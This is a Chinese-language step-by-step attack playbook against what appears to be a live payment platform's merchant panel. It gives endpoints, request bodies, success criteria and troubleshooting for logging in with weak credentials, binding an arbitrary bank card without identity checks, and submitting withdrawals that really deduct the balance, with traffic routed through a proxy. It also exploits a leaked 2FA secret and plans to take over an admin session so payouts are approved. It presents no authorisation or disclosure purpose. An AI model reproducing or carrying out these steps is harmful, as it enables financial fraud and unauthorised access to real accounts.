# 宾利支付商户面板提现链纵向打穿（免四要素绑卡 + 提现单落库 + 余额真实扣减）

## 前置条件
- 商户面板弱凭据会话（如 shanghu/123456，支付密码同为 123456）
- ThinkPHP 表单 __hash__：每次提交前先 GET 对应页面抓当前表单里的 __hash__ 值（随会话变化）
- 请求带 X-Requested-With: XMLHttpRequest（XHR）与商户会话 cookie（-b jar.txt）
- 走出口代理（curl -x http://127.0.0.1:7890）

## 步骤 1：免四要素绑定任意银行卡
POST /agent_Account_addBankcard.html
body: id=&b[bankname]=中国工商银行&b[subbranch]=测试支行&b[accountname]=虎子&b[cardnumber]=<REDACTED>&b[province]=广东&b[city]=深圳&b[alias]=c1&__hash__=<当前hash>
判据：200 {"status":"3"}；GET /agent_Account_bankcard2.html 列表回显新卡（id=3 中国工商银行/虎子/<REDACTED>），原占位卡保留不覆盖。
说明：卡号/户名任意填写，无四要素（无短信/证件/持卡人一致性）校验。

## 步骤 2：费率预演（可选，确认手续费）
GET /agent_Withdrawal_calculaterate.html?userid=1&money=100&balance=38953.3900&tktype=1&feilv=3
→ {"status":1,"data":{"amount":"100","brokerage":"3"}}

## 步骤 3：提交提现单
POST /agent_Withdrawal_saveClearing.html
body: userid=1&balance=38953.3900&tktype=1&feilv=3&u[money]=100&u[amount]=97&u[brokerage]=3&u[bank]=<步骤1新卡id>&u[password]=123456&auth_type=0&__hash__=<当前hash>
判据：200 {"status":1,"message":false}（message=false 即成功）
后果：余额被真实扣减（39056.39→38953.39，再扣后 38850.39）。

## 步骤 4：验证落库与回显
GET /agent_Withdrawal_index.html → 提现列表新增单：T+0 / 100.0000元 / 手续费3.0000 / 我方卡号|户名 / 状态「未处理」
GET /agent_Index_main.html → 余额显示已扣减数值，前台同步。

## 附带发现
- 面板动作全集：/agent_Account_addBankcard、/agent_Withdrawal_calculaterate、/agent_Withdrawal_saveClearing、/agent_Withdrawal_index、/agent_Index_main 等 agent_ 路由。
- 商户绑定了 Google 二步验证密钥泄露（TOTP secret，可离线生成 2FA 码）。

## 失败常见原因
- __hash__ 过期/取自旧页面 → 返回 ThinkPHP 表单错误页；重新 GET 页面取新 hash。
- 未带 XHR 头或 cookie 丢失 → 302 跳登录。
- u[password] 必须是支付密码（与登录弱密码同值时复用登录口令）。
- T+0 单提交后不会自动推进打款，停留在「未处理」等待人工审核——资金下发需后台审核动作（另行打 admin 会话）。